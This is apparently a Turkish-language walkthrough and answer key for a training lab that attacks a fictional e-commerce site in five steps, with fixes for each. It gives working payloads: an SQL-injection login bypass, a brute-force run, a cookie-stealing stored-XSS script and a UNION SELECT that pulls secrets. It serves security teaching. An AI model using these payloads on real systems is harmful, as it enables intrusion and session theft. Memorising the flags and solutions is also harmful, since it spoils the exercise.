# NovaShop Security Lab — Adım Adım Çözüm Kitabı

🌐 **Türkçe** · [English](en.md) · [Deutsch](de.md) · [PDF (3 dil)](NovaShop-Security-Lab-Cozum-Kitabi.pdf)

## Giriş

NovaShop Security Lab, sahte bir e-ticaret sitesine ("NovaShop") karşı beş adımlı doğrusal bir senaryo çalıştıran, kendi kendine yeten bir siber güvenlik eğitim platformudur. Her adımda gerçek bir zafiyet istismar edilir, dinamik bir `FLAG{...}` yakalanır ve zafiyetli kodun yanında güvenli kod karşılaştırmalı olarak gösterilir.

**Hedef:** Beş adımı sırayla çözmek, her adımda 100 puan toplamak (toplam 500) ve her zafiyet sınıfının hem istismarını hem de düzeltmesini öğrenmek.

**Akış kuralı:** Senaryo doğrusaldır. Skor motoru (`server/engine.mjs`) kuralı sunucu tarafında doğrular — bir adımın bayrağı, yalnızca eşleşen istismar gözlemlendikten (`evidence`) sonra kabul edilir. Sonraki adımın bayrağını erkenden bilsen bile giremezsin.

**Puanlama:** Tamamlanan her adım +100 puan; açılan her ipucu −10 puan (adım başına en fazla 3). Skor hiçbir zaman negatife düşmez.

> ⚠️ **Yasal uyarı:** Bu teknikleri yalnızca bu laboratuvarda veya açıkça test yetkin olan sistemlerde uygula. Tüm veriler kurgusaldır. Labı asla canlı ortama ya da halka açık internete koyma.

## Kurulum

Tam zafiyetli yığını çalıştırmanın iki yolu var.

**Docker (önerilen):**

```bash
docker compose up --build
# aç: http://localhost:4100
```

**Yerel (Docker'sız):**

```bash
npm install
npm run lab   # UI'yi derler; engine + target + gateway + bot başlatır
# aç: http://127.0.0.1:4100
```

Bot (Adım 4) için Chromium yoksa bir kez kur: `npx playwright install chromium`.

**Tarayıcı içi demo (backend yok):** GitHub Pages statik derlemesi aynı beş adımı simüle eder: https://smyrna-pergamum.github.io/NovaShop-Security-Lab/

Ekran iki panelden oluşur: solda **NovaShop mağazası (~%70)** (simüle adres çubuğuyla), sağda **eğitim asistanı (~%30)** (ilerleme haritası, görev kartı, kademeli ipuçları, skor, sayaç ve Reset Lab).

## Zafiyetler — özet tablo

| # | Görev | Zafiyet sınıfı | İstismar anahtarı |
|---|-------|----------------|-------------------|
| 1 | Unutulmuş yedek | Güvenlik yanlış yapılandırması | `robots.txt` → `/backup-config/.env.bak` |
| 2 | Açık kapı | SQL enjeksiyonu — giriş atlatma | `' OR 1=1 --` |
| 3 | Zayıf kasa | Kaba kuvvet — hız sınırı yok | `summer2024` |
| 4 | Sürprizli yorum | Stored XSS — bot çerezi sızdırır | `<script>fetch('/api/v1/collect?cookie='+…)</script>` |
| 5 | Kataloğun arkası | UNION tabanlı SQL enjeksiyonu | `' UNION SELECT id, secret, 0 FROM master_secrets --` |

## Adım adım çözümler

### Adım 1 — Keşif ve yanlış yapılandırma

1. `/robots.txt` adresini aç; `Disallow: /backup-config/` satırını gör.
2. `/backup-config/` dizinine git, `/backup-config/.env.bak` dosyasını aç.
3. İçindeki `DISCOVERY_KEY` değeri **Flag 1**'dir. Dosya okunduğunda `evidence(1)` tetiklenir.

**Neden işe yarıyor:** `robots.txt` bir erişim engeli değildir; gizli dizinleri saldırgana gösterir. Yedek dosyalar web kökünde kaldığında kimlik doğrulaması olmadan indirilebilir.

### Adım 2 — Giriş atlatma (SQL injection)

1. Yönetici e-postasını kullan: `admin@novashop.lab`.
2. Parola alanına şunu gir: `' OR 1=1 --`
3. Oluşan sorgu `... AND password = '' OR 1=1 --'` olur; `OR 1=1` her zaman doğru döner, `--` gerisini yoruma alır. Parolayı bilmeden yönetici oturumu (JWT) açılır → **Flag 2**.

### Adım 3 — Kaba kuvvet (brute force)

1. Yönetici oturumu açıkken (Adım 2) "Finansal Kasa" formunu kullan.
2. Paneldeki "Listeyi dene" butonu 50 kelimelik listeyi `/api/v1/vault-unlock` adresine sırayla gerçek POST istekleri olarak gönderir (hız sınırı olmadığı için hepsi denenir).
3. Doğru parola: `summer2024`. `200 OK` yanıtı → **Flag 3**.

### Adım 4 — Stored XSS

1. Yönetici olarak bir ürün yorumu kaydet ve içine payload enjekte et:

   ```html
   <script>fetch('/api/v1/collect?cookie='+encodeURIComponent(document.cookie))</script>
   ```

2. Arka plandaki **Sanal Yönetici Botu** (headless Chromium) moderasyon sayfasını her 10 sn'de bir ziyaret eder. Çerezde `HttpOnly` olmadığı için `document.cookie` okunur ve `/api/v1/collect` adresine gönderilir.
3. Panel çerez yakalanana kadar `/api/v1/capture` adresini yoklar; yakalanan çerez → **Flag 4**.

**İzolasyon:** Bot yalnızca `/bot/reviews` ve `/api/v1/collect` adreslerine istek atabilir; container'ın dış ağ erişimi kapalıdır.

### Adım 5 — UNION tabanlı SQL injection

1. `/api/v1/products?category=` parametresi üç sütunlu (`id, name, price`) bir sorguya birleştiriliyor.
2. Şu payload'u kullan:

   ```
   /api/v1/products?category=' UNION SELECT id, secret, 0 FROM master_secrets --
   ```

3. `master_secrets` tablosundaki sır, ürün adı sütununda ekrana gelir → **Master Flag (Flag 5)**. Sütun sayısı yanlışsa veritabanı "same number of result columns" hatası verir; bu, doğru sayıyı (3) bulman için ipucudur.

## Düzeltme özeti ve kontrol listesi

| Zafiyet | Temel düzeltme |
|---------|----------------|
| Yanlış yapılandırma | Sırları web kökü dışında tut; yedek/gizli dosyalara erişimi reddet; sızan kimlik bilgilerini rotasyona sok |
| SQL injection (giriş) | Prepared statements (parametrik sorgu); parolaları hash'le ve doğrula; yalnızca doğrulamadan sonra kısa ömürlü oturum ver |
| Brute force | Güçlü parola + hesap bazlı hız sınırı + ilerleyen gecikme + denetim/izleme |
| Stored XSS | Yorumu metin olarak yaz (`textContent`); gereken HTML'i allowlist ile temizle; `HttpOnly` / `Secure` / `SameSite` çerez + CSP |
| UNION SQL injection | Allowlist + parametrik sorgu; en az yetki; sırları katalogdan ayır; genel hata mesajı |

**Hızlı kontrol listesi:**

- [ ] Beş bayrak da sırayla yakalandı (hedef: 500 puan).
- [ ] Her adımda zafiyetli kod ile güvenli kod karşılaştırıldı.
- [ ] Lab yalnızca localhost / izole ağda çalıştırıldı.
- [ ] Teknikler yalnızca yetkili sistemlerde kullanıldı.

Ayrıntılı eğitmen notları: [docs/egitim/](../egitim/README.md)
